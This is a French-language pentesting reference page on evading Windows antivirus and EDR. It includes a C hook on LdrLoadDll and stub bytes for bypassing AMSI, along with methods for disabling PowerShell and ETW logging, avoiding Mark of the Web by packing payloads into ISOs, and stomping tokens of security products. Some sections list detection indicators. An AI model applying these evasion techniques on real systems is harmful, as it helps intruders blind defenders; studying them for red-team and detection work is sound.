Les extraits PowerShell publiés construisent `$sb`, mais ne l’invoquent **pas** ; `& $sb` est nécessaire pour illustrer l’incompatibilité dans cet exemple autonome. Leur initialisation inutilisée de `System.Net.WebClient` ne fait pas partie du mécanisme AST.<sup>[[59]](#references)[[60]](#references)</sup> La journalisation des blocs de script peut consigner un texte trompeur, mais la journalisation des modules peut tout de même révéler les commandes exécutées.<sup>[[58]](#references)[[60]](#references)</sup> Il ne s’agit pas d’un contournement complet de la journalisation. L’[exemple distinct de résolution des modules et des applets de commande PowerShell](basic-powershell-for-pentesters/#psmodulepath-and-cmdlet-name-collisions) a d’autres prérequis.

### <span class="translation-source-anchor" id="amsi-com-scan-pointer-redirection-instead-of-amsiscanbuffer-patching"></span>Redirection du pointeur d’analyse COM d’AMSI plutôt que correctif de `AmsiScanBuffer`

Un autre contournement local au processus laisse le point d’entrée `AmsiScanBuffer` intact. Dans le chargeur .NET 64 bits décrit, un objet COM AMSI est créé à partir du CLSID `fdb00e52-a214-4aa1-8fba-4357bb0072ec` ; `Marshal.GetIUnknownForObject()` fournit le pointeur d’interface, et son emplacement de vtable au décalage `0x18` sert de cible à l’appel d’analyse. Le chargeur modifie un pointeur natif de `Console.Clear()` à l’aide d’un petit stub x64, remplace cette entrée de vtable par le stub avec `VirtualProtect()`, puis restaure la protection initiale de la page. La largeur de pointeur 64 bits et la disposition COM attendue sont toutes deux des prérequis ; il ne s’agit pas d’un décalage générique applicable à des interfaces AMSI ou à des versions quelconques. Les étapes précédemment observées sont le [chargement d’un fichier compagnon signé AppDomainManager](windows-local-privilege-escalation/dll-hijacking/#signed-appdomainmanager-type-as-a-configuration-file-gadget) et la [désérialisation RESX](../pentesting-web/deserialization/basic-.net-deserialization-objectdataprovider-gadgets-expandedwrapper-and-json.net.md#resx-resource-parsing-to-binaryformatter-and-xaml).<sup>[[51]](#references)</sup>

Les octets du stub observés sont `41 C7 00 01 00 00 00 33 C0 C3` : ils écrivent **1** dans le pointeur de résultat `r8` et renvoient **0** dans `eax`. Ainsi, l’affirmation rapportée selon laquelle le résultat de l’analyse est `AMSI_RESULT_CLEAN` (0) confond la valeur de retour `S_OK` avec l’énumération de sortie. Dans l’ordre documenté de `AMSI_RESULT`, le résultat **1** correspond à `AMSI_RESULT_NOT_DETECTED` ; il reste inférieur au seuil de détection.<sup>[[51]](#references)[[52]](#references)[[53]](#references)</sup>

### <span class="translation-source-anchor" id="blocking-amsi-by-preventing-amsidll-load-ldrloaddll-hook"></span>Bloquer AMSI en empêchant le chargement d’amsi.dll (hook LdrLoadDll)

AMSI n’est initialisé qu’après le chargement de `amsi.dll` dans le processus actuel. Un contournement robuste et indépendant du langage consiste à placer un hook en mode utilisateur sur `ntdll!LdrLoadDll`, qui renvoie une erreur lorsque le module demandé est `amsi.dll`. Par conséquent, AMSI ne se charge jamais et aucune analyse n’a lieu pour ce processus.<sup>[[23]](#references)</sup>

Aperçu de l’implémentation (pseudocode C/C++ x64) :
```c
#include <windows.h>
#include <winternl.h>

typedef NTSTATUS (NTAPI *pLdrLoadDll)(PWSTR, ULONG, PUNICODE_STRING, PHANDLE);
static pLdrLoadDll realLdrLoadDll;

NTSTATUS NTAPI Hook_LdrLoadDll(PWSTR path, ULONG flags, PUNICODE_STRING module, PHANDLE handle){
    if (module && module->Buffer){
        UNICODE_STRING amsi; RtlInitUnicodeString(&amsi, L"amsi.dll");
        if (RtlEqualUnicodeString(module, &amsi, TRUE)){
            // Pretend the DLL cannot be found → AMSI never initialises in this process
            return STATUS_DLL_NOT_FOUND; // 0xC0000135
        }
    }
    return realLdrLoadDll(path, flags, module, handle);
}

void InstallHook(){
    HMODULE ntdll = GetModuleHandleW(L"ntdll.dll");
    realLdrLoadDll = (pLdrLoadDll)GetProcAddress(ntdll, "LdrLoadDll");
    // Apply inline trampoline or IAT patching to redirect to Hook_LdrLoadDll
    // e.g., Microsoft Detours / MinHook / custom 14‑byte jmp thunk
}
```
Remarques
- Fonctionne aussi bien avec PowerShell, WScript/CScript que les chargeurs personnalisés (tout ce qui chargerait autrement AMSI).
- À combiner avec l’envoi des scripts via stdin (`PowerShell.exe -NoProfile -NonInteractive -Command -`) pour éviter les longues traces en ligne de commande.
- Utilisé par des chargeurs exécutés via des LOLBins (par exemple, `regsvr32` appelant `DllRegisterServer`).

L’outil **[https://github.com/Flangvik/AMSI.fail](https://github.com/Flangvik/AMSI.fail)** génère également des scripts pour contourner AMSI.
L’outil **[https://amsibypass.com/](https://amsibypass.com/)** génère également des scripts pour contourner AMSI en évitant la détection par signature grâce à des fonctions définies par l’utilisateur, des variables et des expressions de caractères aléatoires, et en appliquant une casse aléatoire aux mots-clés PowerShell.

**Supprimer la signature détectée**

Vous pouvez utiliser un outil tel que **[https://github.com/cobbr/PSAmsi](https://github.com/cobbr/PSAmsi)** et **[https://github.com/RythmStick/AMSITrigger](https://github.com/RythmStick/AMSITrigger)** pour supprimer de la mémoire du processus actuel la signature AMSI détectée. Cet outil analyse la mémoire du processus actuel à la recherche de la signature AMSI, puis la remplace par des instructions NOP, ce qui la supprime effectivement de la mémoire.

**Produits AV/EDR utilisant AMSI**

Vous trouverez une liste des produits AV/EDR utilisant AMSI dans **[https://github.com/subat0mik/whoamsi](https://github.com/subat0mik/whoamsi)**.

**Utiliser PowerShell version 2**
Si vous utilisez PowerShell version 2, AMSI ne sera pas chargé. Vous pourrez donc exécuter vos scripts sans qu'ils soient analysés par AMSI. Voici comment procéder :

```bash
powershell.exe -version 2
```

## <span class="translation-source-anchor" id="ps-logging"></span>Journalisation PS

La journalisation PowerShell est une fonctionnalité qui permet d'enregistrer toutes les commandes PowerShell exécutées sur un système. Elle peut être utile à des fins d'audit et de dépannage, mais elle peut aussi constituer un **problème pour les attaquants qui cherchent à échapper à la détection**.

Pour contourner la journalisation PowerShell, vous pouvez utiliser les techniques suivantes :

- **Désactiver la transcription PowerShell et la journalisation des modules** : vous pouvez utiliser un outil tel que [https://github.com/leechristensen/Random/blob/master/CSharp/DisablePSLogging.cs](https://github.com/leechristensen/Random/blob/master/CSharp/DisablePSLogging.cs) à cette fin.
- **Utiliser PowerShell version 2** : si vous utilisez PowerShell version 2, AMSI ne sera pas chargé. Vous pourrez donc exécuter vos scripts sans qu'ils soient analysés par AMSI. Voici comment procéder : `powershell.exe -version 2`
- **Utiliser une session PowerShell non gérée** : utilisez [UnmanagedPowerShell](https://github.com/leechristensen/UnmanagedPowerShell) pour héberger PowerShell sans lancer `powershell.exe` (l'approche utilisée par `powerpick` de Cobalt Strike). Cela permet d'échapper aux contrôles spécifiquement liés au processus `powershell.exe`, mais ne désactive pas en soi AMSI, la journalisation des blocs de script ni les autres défenses PowerShell ; la couverture dépend du moteur d'exécution et de l'implémentation de l'hôte.


## Obfuscation

> [!TIP]
> Plusieurs techniques d'obfuscation reposent sur le chiffrement des données, ce qui augmente l'entropie du binaire et facilite sa détection par les antivirus et les solutions EDR. Soyez prudent et n'appliquez éventuellement le chiffrement qu'à certaines sections sensibles de votre code ou qui doivent être dissimulées.

### <span class="translation-source-anchor" id="deobfuscating-confuserex-protected-net-binaries"></span>Désobfuscation de binaires .NET protégés par ConfuserEx

Lors de l'analyse de logiciels malveillants utilisant ConfuserEx 2 (ou des forks commerciaux), il est courant de rencontrer plusieurs couches de protection qui bloquent les décompilateurs et les bacs à sable.  Le processus ci-dessous permet de manière fiable de **restaurer un IL presque identique à l'original** , qui peut ensuite être décompilé en C# avec des outils tels que dnSpy ou ILSpy.<sup>[[10]](#references)</sup>

1.  Suppression de l'anti-altération – ConfuserEx chiffre chaque *corps de méthode* et le déchiffre dans le constructeur statique du *module* (`<Module>.cctor`).  Il modifie également la somme de contrôle PE : toute modification provoquera donc un plantage du binaire.  Utilisez **AntiTamperKiller** pour localiser les tables de métadonnées chiffrées, récupérer les clés XOR et réécrire un assembly propre :
   ```bash
   # https://github.com/wwh1004/AntiTamperKiller
   python AntiTamperKiller.py Confused.exe Confused.clean.exe
   ```
   La sortie contient les 6 paramètres anti-altération (`key0-key3`, `nameHash`, `internKey`) qui peuvent être utiles pour créer votre propre outil de dépaquetage.

2.  Récupération des symboles et du flux de contrôle – transmettez le fichier *propre* à **de4dot-cex** (un fork de de4dot adapté à ConfuserEx).
   ```bash
   de4dot-cex -p crx Confused.clean.exe -o Confused.de4dot.exe
   ```
   Options :
     • `-p crx` – sélectionne le profil ConfuserEx 2
     • de4dot annule l'aplatissement du flux de contrôle, restaure les espaces de noms, les classes et les noms de variables d'origine, et déchiffre les chaînes constantes.

3.  Suppression des appels proxy – ConfuserEx remplace les appels directs de méthodes par de légères enveloppes (également appelées *appels proxy*) afin de compliquer davantage la décompilation. Supprimez-les avec **ProxyCall-Remover** :
   ```bash
   ProxyCall-Remover.exe Confused.de4dot.exe Confused.fixed.exe
   ```
   Après cette étape, vous devriez observer des API .NET normales telles que `Convert.FromBase64String` ou `AES.Create()`, plutôt que des fonctions d’encapsulation opaques (`Class8.smethod_10`, …).

4.  Nettoyage manuel – exécutez le binaire obtenu dans dnSpy, puis recherchez de grandes chaînes Base64 ou l’utilisation de `RijndaelManaged`/`TripleDESCryptoServiceProvider` pour localiser la charge utile *réelle* . Souvent, le logiciel malveillant la stocke sous forme de tableau d’octets encodé en TLV, initialisé à l’intérieur de `<Module>.byte_0`.

La chaîne ci-dessus rétablit le flux d’exécution **sans** avoir besoin d’exécuter l’échantillon malveillant – ce qui est utile lorsqu’on travaille sur une station de travail hors ligne.

> 🛈  ConfuserEx produit un attribut personnalisé nommé `ConfusedByAttribute`, qui peut servir d’indicateur de compromission (IOC) pour trier automatiquement les échantillons.

#### <span class="translation-source-anchor" id="one-liner"></span>En une ligne
```bash
autotok.sh Confused.exe  # wrapper that performs the 3 steps above sequentially
```

---

- [**InvisibilityCloak**](https://github.com/h4wkst3r/InvisibilityCloak) **: obfuscateur C#**
- [**Obfuscator-LLVM**](https://github.com/obfuscator-llvm/obfuscator) : L’objectif de ce projet est de fournir une version open source de la suite de compilation [LLVM](http://www.llvm.org/), capable d’améliorer la sécurité des logiciels grâce à l’[obfuscation du code](<http://en.wikipedia.org/wiki/Obfuscation_(software)>) et à la protection contre les altérations.
- [**ADVobfuscator**](https://github.com/andrivet/ADVobfuscator) : ADVobfuscator montre comment utiliser le langage `C++11/14` pour générer, à la compilation, du code obfusqué sans outil externe ni modification du compilateur.
- [**obfy**](https://github.com/fritzone/obfy) : ajoute une couche d’opérations obfusquées générées par le framework de métaprogrammation de templates C++, ce qui compliquera un peu la tâche de la personne cherchant à craquer l’application.
- [**Alcatraz**](https://github.com/weak1337/Alcatraz) : Alcatraz est un obfuscateur de binaires x64 capable d’obfusquer différents fichiers PE, notamment les fichiers .exe, .dll et .sys
- [**metame**](https://github.com/a0rtega/metame) : Metame est un moteur de code métamorphique simple pour des exécutables quelconques.
- [**ropfuscator**](https://github.com/ropfuscator/ropfuscator) : ROPfuscator est un framework d’obfuscation du code à granularité fine pour les langages pris en charge par LLVM, utilisant la programmation orientée retour (ROP). ROPfuscator obfusque un programme au niveau du code assembleur en transformant les instructions classiques en chaînes ROP, contrecarrant ainsi notre conception intuitive du flux de contrôle normal.
- [**Nimcrypt**](https://github.com/icyguider/nimcrypt) : Nimcrypt est un crypteur PE .NET écrit en Nim.
- [**inceptor**](https://github.com/klezVirus/inceptor) : Inceptor peut convertir des fichiers EXE/DLL existants en shellcode, puis les charger

### <span class="translation-source-anchor" id="llvm-compiler-assisted-per-function-self-masking"></span>Masquage individuel des fonctions assisté par le compilateur LLVM

Au lieu de masquer un implant entier uniquement pendant sa période de veille, un backend LLVM X86 modifié peut maintenir certaines fonctions masquées par XOR lorsqu’elles sont inactives. La preuve de concept Function Peekaboo sélectionne les noms démanglés contenant `REG_`, injecte des stubs d’entrée et de sortie indépendants de la position autour du code machine final, et émet un gestionnaire de masquage commun dans `.text` ; les signatures au niveau du code source et la convention d’appel Windows x64 restent inchangées.<sup>[[38]](#references)[[39]](#references)</sup>

#### <span class="translation-source-anchor" id="backend-control-flow-transformation"></span>Transformation du flux de contrôle du backend

Cette étape intervient après la sélection des instructions et l’optimisation, car la transformation doit couvrir **chaque retour émis** et connaître la disposition exacte du code x86. Un `MachineFunctionPass` exécuté avant l’émission repère le dernier `MachineInstr::isReturn()`, le supprime afin que le chemin final continue directement vers l’épilogue ajouté, et remplace les retours précédents par `JMP_1 handler`. Conservez toute la destruction de pile/cadre générée par le compilateur avant chaque retour ; ne redirigez que l’instruction de retour elle-même.<sup>[[38]](#references)[[39]](#references)</sup>

`X86AsmPrinter::emitFunctionBodyStart()` et `emitFunctionBodyEnd()` émettent les stubs propres à chaque fonction, tandis que `emitEndOfAsmFile()` émet le gestionnaire. Les symboles partagés entre les étapes d’émission permettent à un branchement du prologue de cibler son épilogue ultérieur ; pour un `je` proche émis manuellement, écrivez `0F 84`, suivi de l’expression MC sur quatre octets `target - address_after_je`. Les appels et les sauts vers le gestionnaire peuvent plutôt être émis sous forme d’objets `MCInst` (`CALL64pcrel32` et `JMP_1`). Une passe doit renvoyer `false` pour une fonction non sélectionnée si elle n’a rien modifié ; la PoC renvoie incorrectement `true` dans ce cas.<sup>[[38]](#references)[[39]](#references)</sup>

#### <span class="translation-source-anchor" id="metadata-and-pre-crt-initialization"></span>Métadonnées et initialisation pré-CRT

La PoC place une clé XOR et des enregistrements de 16 octets contenant un pointeur de fonction relocalisé par le chargeur ainsi qu’une longueur à l’exécution dans `.funcmeta`. Bien que le champ C soit un `uint32_t`, le gestionnaire accède à un QWORD à l’offset `+8` de l’enregistrement, consommant la longueur et son remplissage, et avance de `0x10` octets d’un enregistrement à l’autre. Les noms des sections PE ne font que huit octets ; la recherche à l’exécution voit donc `.funcmet`. Un outil de patch externe ajoute un `.stub` exécutable, enregistre dans le stub le RVA de l’ancien point d’entrée et redirige `AddressOfEntryPoint` ; le stub PIC récupère l’adresse de base de l’image depuis `gs:[0x60]` → `[PEB+0x10]`, parcourt les importations PE32+ pour résoudre un `VirtualProtect` déjà importé, et s’exécute avant le CRT.<sup>[[38]](#references)[[39]](#references)</sup>

L’initialisation définit une sentinelle dans `gs:[0xE8]` et appelle chaque fonction des métadonnées. Son prologue, toujours lisible, enregistre le début de la fonction dans `gs:[0xF0]`, détecte la sentinelle et ignore le corps encore non chiffré. L’épilogue utilise alors `call handler` ; après que le gestionnaire a sauvegardé 13 registres (`0x68` octets), l’adresse de retour à `[rsp+0x68]` correspond à la fin de la fonction transformée, de sorte que `end - start` peut être écrit dans son enregistrement de métadonnées. Le stub efface la sentinelle et saute à `ImageBase + original_entry_point_RVA` une fois tous les corps masqués.<sup>[[38]](#references)[[39]](#references)</sup>

Lors d’un appel normal, le prologue appelle le même gestionnaire symétrique pour décoder le corps. Le chemin final tombe dans l’épilogue ajouté, tandis que chaque retour antérieur saute directement au gestionnaire partagé. L’épilogue normal utilise également `jmp handler` plutôt que `call` ; ainsi, après le nouveau masquage, le `ret` du gestionnaire consomme l’adresse de retour de l’appelant d’origine et préserve le résultat de la fonction dans `RAX`.<sup>[[38]](#references)[[39]](#references)</sup>

#### <span class="translation-source-anchor" id="masking-primitive-and-analysis-indicators"></span>Primitive de masquage et indicateurs d’analyse

Le gestionnaire trouve l’enregistrement courant, ignore le prologue visible de longueur fixe ( `0x46` octets dans cette compilation), passe le reste en `PAGE_EXECUTE_READWRITE`, applique un XOR octet par octet avec l’octet de poids faible de la clé, puis le repasse en `PAGE_EXECUTE_READ`. La même boucle décode donc à l’entrée et encode à chaque sortie normale.<sup>[[38]](#references)[[39]](#references)</sup>

Les indicateurs à fort signal de cette conception comprennent :<sup>[[38]](#references)[[39]](#references)</sup>

- un point d’entrée situé dans un `.stub` exécutable et une section `.funcmet` contenant une clé ainsi que des pointeurs `.text` relocalisés ;
- l’analyse pré-CRT du PEB, de la table d’importation et de la table des sections, suivie d’appels via chaque pointeur de métadonnées ;
- des prologues PIC `call`/`pop` identiques et de nombreux sites de retour redirigés vers un seul gestionnaire ;
- écrit dans `gs:[0xE8]`, `gs:[0xF0]` et `gs:[0xF8]`, puis effectue des transitions répétées avec `VirtualProtect` et des écritures XOR octet par octet dans des pages exécutables adossées à l’image.

Il s’agit d’une évasion des scanners mémoire, et non d’une protection cryptographique : le fichier modifié contient toujours le corps original en clair, et un débogueur peut s’arrêter sur `VirtualProtect` ou sur la boucle XOR et vider la fonction active. Le XOR sur un seul octet, les métadonnées lisibles et la limite fixe `0x46` rendent également la récupération hors ligne simple.<sup>[[38]](#references)[[39]](#references)</sup>

> [!WARNING]
> Les emplacements TEB de la PoC sont propres à chaque thread, mais les pages de code modifiées sont communes à tout le processus. Une entrée concurrente ou récursive peut donc réactiver les instructions pendant qu’une autre invocation s’exécute ; les exceptions et les sorties non locales peuvent également contourner le rechiffrement. Une implémentation robuste doit synchroniser les transitions, restaurer la protection réellement renvoyée par `lpflOldProtect`, éviter les longueurs de stub codées en dur, vérifier l’alignement de la pile x64 pour les chemins `call` et `jmp`, et appeler `FlushInstructionCache` après la réécriture d’octets exécutables. Microsoft indique explicitement qu’il incombe à l’appelant d’assurer la cohérence du cache d’instructions lorsque du code exécutable est modifié.<sup>[[38]](#references)[[39]](#references)[[40]](#references)</sup>

## <span class="translation-source-anchor" id="smartscreen--motw"></span>SmartScreen et MoTW

Vous avez peut-être vu cet écran en téléchargeant certains exécutables depuis Internet et en les lançant.

Microsoft Defender SmartScreen est un mécanisme de sécurité destiné à protéger l’utilisateur final contre l’exécution d’applications potentiellement malveillantes.

<figure><img src="../images/image (664).png" alt=""><figcaption></figcaption></figure>

SmartScreen repose principalement sur un système de réputation : les applications rarement téléchargées déclenchent SmartScreen, qui avertit alors l’utilisateur final et l’empêche d’exécuter le fichier (celui-ci peut toutefois toujours être exécuté en cliquant sur « Plus d’informations » → « Exécuter quand même »).

**MoTW** (Mark of The Web, ou marque du Web) est un [flux de données alternatif NTFS](<https://en.wikipedia.org/wiki/NTFS#Alternate_data_stream_(ADS)>) nommé Zone.Identifier, créé automatiquement lors du téléchargement de fichiers depuis Internet, avec l’URL de leur provenance.

<figure><img src="../images/image (237).png" alt=""><figcaption><p>Vérification de l’ADS Zone.Identifier d’un fichier téléchargé depuis Internet.</p></figcaption></figure>

> [!TIP]
> Il est important de noter que les exécutables signés avec un certificat de signature **de confiance** **ne déclenchent pas SmartScreen**.

Un moyen très efficace d’empêcher l’attribution de la marque du Web à vos charges utiles consiste à les regrouper dans un conteneur, par exemple une image ISO. Cela s’explique par le fait que la marque du Web (MOTW) **ne peut pas** être appliquée aux volumes **non NTFS** .

<figure><img src="../images/image (640).png" alt=""><figcaption></figcaption></figure>

[**PackMyPayload**](https://github.com/mgeeky/PackMyPayload/) est un outil qui regroupe des charges utiles dans des conteneurs de sortie afin de contourner la marque du Web.

Exemple d’utilisation :

```bash
PS C:\Tools\PackMyPayload> python .\PackMyPayload.py .\TotallyLegitApp.exe container.iso

+      o     +              o   +      o     +              o
    +             o     +           +             o     +         +
    o  +           +        +           o  +           +          o
-_-^-^-^-^-^-^-^-^-^-^-^-^-^-^-^-^-_-_-_-_-_-_-_,------,      o
   :: PACK MY PAYLOAD (1.1.0)       -_-_-_-_-_-_-|   /\_/\
   for all your container cravings   -_-_-_-_-_-~|__( ^ .^)  +    +
-_-_-_-_-_-_-_-_-_-_-_-_-_-_-_-_-__-_-_-_-_-_-_-''  ''
+      o         o   +       o       +      o         o   +       o
+      o            +      o    ~   Mariusz Banach / mgeeky    o
o      ~     +           ~          <mb [at] binary-offensive.com>
    o           +                         o           +           +

[.] Packaging input file to output .iso (iso)...
Burning file onto ISO:
    Adding file: /TotallyLegitApp.exe

[+] Generated file written to (size: 3420160): container.iso
```

Voici une démonstration du contournement de SmartScreen en regroupant des charges utiles dans des fichiers ISO avec [PackMyPayload](https://github.com/mgeeky/PackMyPayload/)

<figure><img src="../images/packmypayload_demo.gif" alt=""><figcaption></figcaption></figure>

## ETW

Event Tracing for Windows (ETW) est un puissant mécanisme de journalisation de Windows qui permet aux applications et aux composants système de **consigner des événements**. Toutefois, les produits de sécurité peuvent également s’en servir pour surveiller et détecter les activités malveillantes.

Comme pour la désactivation (le contournement) d’AMSI, il est également possible de faire en sorte que la fonction **`EtwEventWrite`** du processus en espace utilisateur retourne immédiatement sans consigner aucun événement. Pour cela, la fonction est modifiée en mémoire afin qu’elle retourne immédiatement, désactivant ainsi de fait la journalisation ETW pour ce processus.

Vous trouverez plus d’informations dans **[https://blog.xpnsec.com/hiding-your-dotnet-etw/](https://blog.xpnsec.com/hiding-your-dotnet-etw/) et [https://github.com/repnz/etw-providers-docs/](https://github.com/repnz/etw-providers-docs/)**.<sup>[[33]](#references)[[34]](#references)</sup>


## <span class="translation-source-anchor" id="c-assembly-reflection"></span>Réflexion d’assembly C#

Le chargement de binaires C# en mémoire est connu depuis un certain temps et reste un excellent moyen d’exécuter vos outils post-exploitation sans vous faire repérer par les antivirus.

Puisque la charge utile sera directement chargée en mémoire sans toucher au disque, nous n’aurons qu’à nous préoccuper du contournement d’AMSI pour l’ensemble du processus.

La plupart des frameworks C2 (sliver, Covenant, metasploit, CobaltStrike, Havoc, etc.) permettent déjà d’exécuter directement en mémoire des assemblys C#, mais il existe différentes façons de procéder :

- **Fourche\&Exécuter**

Cela consiste à **lancer un nouveau processus sacrifiable**, à y injecter votre code malveillant de post-exploitation, à exécuter ce code, puis à terminer le nouveau processus une fois l’opération terminée. Cette méthode présente des avantages et des inconvénients. Son avantage est que l’exécution a lieu **en dehors** du processus de notre implant Beacon. Cela signifie que si un problème survient lors de notre action de post-exploitation ou si celle-ci est détectée, les chances que notre **implant survive** sont **bien plus élevées** . L’inconvénient, c’est que vous avez **davantage de chances** d’être détecté par des **mécanismes de détection comportementale**.

<figure><img src="../images/image (215).png" alt=""><figcaption></figcaption></figure>

- **Intégré**

Il s’agit d’injecter le code malveillant de post-exploitation **dans son propre processus**. Ainsi, vous évitez de créer un nouveau processus et de le faire analyser par un antivirus, mais l’inconvénient est que si l’exécution de votre charge utile se passe mal, vous risquez **bien davantage** de **perdre votre beacon** , car celui-ci pourrait planter.

<figure><img src="../images/image (1136).png" alt=""><figcaption></figcaption></figure>

> [!TIP]
> Pour en savoir plus sur le chargement d’assemblys C#, consultez cet article [https://securityintelligence.com/posts/net-execution-inlineexecute-assembly/](https://securityintelligence.com/posts/net-execution-inlineexecute-assembly/) ainsi que leur BOF InlineExecute-Assembly ([https://github.com/xforcered/InlineExecute-Assembly](https://github.com/xforcered/InlineExecute-Assembly))

Vous pouvez également charger des assemblys C# **depuis PowerShell** ; consultez [Invoke-SharpLoader](https://github.com/S3cur3Th1sSh1t/Invoke-SharpLoader) et [la vidéo de S3cur3th1sSh1t](https://www.youtube.com/watch?v=oe11Q-3Akuk).

## <span class="translation-source-anchor" id="nativeaot-webassembly-repackaging-of-net-tools-wasmforge"></span>Reconditionnement d’outils .NET en WebAssembly NativeAOT (WasmForge)

Les techniques classiques d’`execute-assembly` conservent du MSIL reconnaissable et finissent par initialiser un CLR. **WasmForge** modifie plutôt le substrat d’exécution : il migre un projet C# vers la cible WASI expérimentale NativeAOT-LLVM, le compile à l’avance en WebAssembly et intègre ce module dans un hôte PE Windows basé sur Wazero. Le processus obtenu n’a pas besoin du CLR, du JIT ni de l’hôte `dotnet` de la cible ; les règles fondées uniquement sur les noms des assemblys managés, le chargement du CLR, AMSI ou .NET ETW perdent donc leur visibilité directe. Il s’agit d’une technique d’évasion et de conditionnement, et non d’un contournement des limites de privilèges : le code invité conserve les autorisations de l’outil d’origine et son comportement observable au niveau du système d’exploitation.<sup>[[44]](#references)[[45]](#references)</sup>

### <span class="translation-source-anchor" id="building-a-c-project"></span>Compiler un projet C#

La méthode de compilation recommandée consiste à utiliser l’environnement Docker du projet, qui inclut le SDK .NET 10, la charge de travail NativeAOT-LLVM, le WASI SDK 24.0, l’éditeur de liens et les dépendances de signature. Un fichier `.csproj` est détecté automatiquement ; la compilation en une seule étape effectue la migration, l’application des correctifs de compatibilité, la compilation WASM, la création du PE et la signature.<sup>[[45]](#references)</sup>

```bash
# From the WasmForge repository
make docker-build
make docker-run DOCKER_SRC=/path/to/Seatbelt DOCKER_PROJECT=seatbelt

# Equivalent direct build when all prerequisites are installed
GOOS=windows GOARCH=amd64 ./wasmforge build --win32-apis \
  -o seatbelt.exe /path/to/Seatbelt/Seatbelt/
```

Pour le dépannage ou l’examen du code généré, décomposez le processus en `wasmforge dotnet-migrate <dir>`, `wasmforge dotnet-patch <dir>`, `dotnet publish -c Release -r wasi-wasm`, puis une étape finale `wasmforge build --wasm <module> --nativeaot --win32-apis -o <output.exe>`. L’image de compilation utilise également un wrapper `wasm-component-ld` afin d’éviter l’encodage des composants WASI Preview 2 et de produire le module simple attendu par le runtime intégré.<sup>[[44]](#references)[[45]](#references)</sup>

### <span class="translation-source-anchor" id="bridging-wasm32-c-to-x64-win32"></span>Relier du C# wasm32 à Win32 x64

Il ne s’agit pas d’une recompilation transparente. NativeAOT-WASI ne prend pas en charge certaines fonctionnalités de la BCL liées à Windows, ou les modifie, et un programme invité wasm32 alloue normalement des emplacements de pointeur de quatre octets, alors que les API x64 peuvent renvoyer des pointeurs de huit octets. WasmForge résout ces deux problèmes au moyen des couches générées suivantes :<sup>[[44]](#references)</sup>

1. Un correcteur de sources corrige les différences sémantiques propres à AOT et redirige les appels non pris en charge liés au registre, aux canaux, à WMI, à l’identité, aux services d’annuaire, aux versions de fichiers, à LSA et à d’autres fonctions similaires vers des utilitaires `Wf*`.
2. Un analyseur P/Invoke génère des mappages `DirectPInvoke` pour NativeAOT afin que les appels `[DllImport]` se lient aux symboles C du pont liés statiquement, plutôt que de charger dynamiquement la DLL déclarée dans le processus invité.
3. Les pointeurs destinés à l’hôte utilisent `ulong` en C# et `uint64_t` en C. Un répartiteur générique transmet l’appel au gestionnaire Win32 de l’hôte ; un `out8_mask` indique les véritables emplacements de sortie de huit octets dont les parties hautes doivent être conservées. Les sorties non marquées au format wasm32 sont protégées par une sauvegarde et une restauration afin qu’une écriture x64 ne corrompe pas les quatre octets adjacents.
4. Des ponts dédiés côté hôte prennent en charge les opérations qui ne se prêtent pas à une répartition générique des appels système, comme l’accès au cache de tickets LSA, les opérations Kerberos/BCrypt avec résultats structurés, le trafic TCP vers le KDC et les requêtes LDAP.

Par exemple, un wrapper pour `version.dll!VerQueryValueW` transmet quatre adresses côté hôte et définit les bits 2 et 3 (`0xC`), car le pointeur de valeur et la longueur sont des emplacements de sortie de huit octets. Le wrapper lui-même reste générique et transmet le nom de la DLL, le nom de l’exportation, les arguments et le masque à `wf_call_v2` ; l’hôte effectue la traduction des pointeurs et appelle l’API native.<sup>[[44]](#references)</sup>

```c
uint32_t version_VerQueryValueW_v2(uint64_t block, uint64_t subblock,
    uint64_t value_out, uint64_t length_out) {
    return (uint32_t)wf_call_v2("version.dll", "VerQueryValueW", 4,
        0xC, block, subblock, value_out, length_out);
}
```

### <span class="translation-source-anchor" id="limitations-and-detection-pivots"></span>Limites et pistes de détection

Le code qui utilise abondamment la réflexion, le chargement dynamique d’assemblages, les rappels natifs arbitraires et les structures x64 complexes renvoyées dans la mémoire WASM peut encore nécessiter des correctifs propres à chaque outil ou échouer complètement. Les sockets génériques de WASI Preview 2 peuvent également aboutir à des stubs inactifs ; les outils pris en charge utilisent donc des shims spécifiques aux protocoles. Validez chaque commande par rapport à une compilation native au lieu de supposer que les fonctionnalités sont équivalentes.<sup>[[44]](#references)[[45]](#references)</sup>

Cette technique déplace la télémétrie au lieu de rendre la charge utile invisible. La détection peut se concentrer sur un PE qui contient ou matérialise un module WASM, un comportement de runtime de type Wazero, des allocations et copies inhabituelles de mémoire entre l’hôte et l’invité, une répartition directe générique vers Win32, des anomalies de signature et de ressources PE, ainsi que les appels d’API et le trafic réseau qui en résultent. L’absence d’événements de chargement du CLR, d’AMSI ou d’ETW .NET ne doit donc pas être considérée comme une preuve qu’un processus est inoffensif.<sup>[[44]](#references)</sup>

## <span class="translation-source-anchor" id="using-other-programming-languages"></span>Utilisation d’autres langages de programmation

Comme proposé dans [**https://github.com/deeexcee-io/LOI-Bins**](https://github.com/deeexcee-io/LOI-Bins), il est possible d’exécuter du code malveillant dans d’autres langages en donnant à la machine compromise accès **à l’environnement de l’interpréteur installé sur le partage SMB contrôlé par l’attaquant**.

En donnant accès aux binaires de l’interpréteur et à l’environnement sur le partage SMB, vous pouvez **exécuter du code arbitraire dans ces langages en mémoire** sur la machine compromise.

Le dépôt indique : Defender analyse toujours les scripts, mais l’utilisation de Go, Java, PHP, etc. offre **davantage de possibilités de contourner les signatures statiques**. Des tests avec des scripts de shell inversé aléatoires et non obfusqués dans ces langages se sont révélés concluants.

## <span class="translation-source-anchor" id="webassembly-re-hosting-for-static-analysis-evasion"></span>Réhébergement de WebAssembly pour échapper à l’analyse statique

<a id="bridging-linear-memory-to-native-apis"></a>
<a id="per-build-wasm-vm-polymorphism"></a>
<a id="camouflaging-the-outer-go-executable"></a>

{{#ref}}
virtualized-payload-execution.md#webassembly-re-hosting-for-static-analysis-evasion
{{#endref}}

## TokenStomping

Le token stomping manipule le jeton d’accès d’un produit de sécurité, tel qu’un EDR ou un antivirus. La réduction des privilèges du jeton peut laisser le processus en cours d’exécution tout en l’empêchant d’effectuer des actions d’inspection ou de correction nécessitant des privilèges élevés.

Pour empêcher cela, Windows pourrait **empêcher les processus externes** d’obtenir des handles sur les jetons des processus de sécurité.

- [**https://github.com/pwn1sher/KillDefender/**](https://github.com/pwn1sher/KillDefender/)
- [**https://github.com/MartinIngesen/TokenStomp**](https://github.com/MartinIngesen/TokenStomp)
- [**https://github.com/nick-frischkorn/TokenStripBOF**](https://github.com/nick-frischkorn/TokenStripBOF)
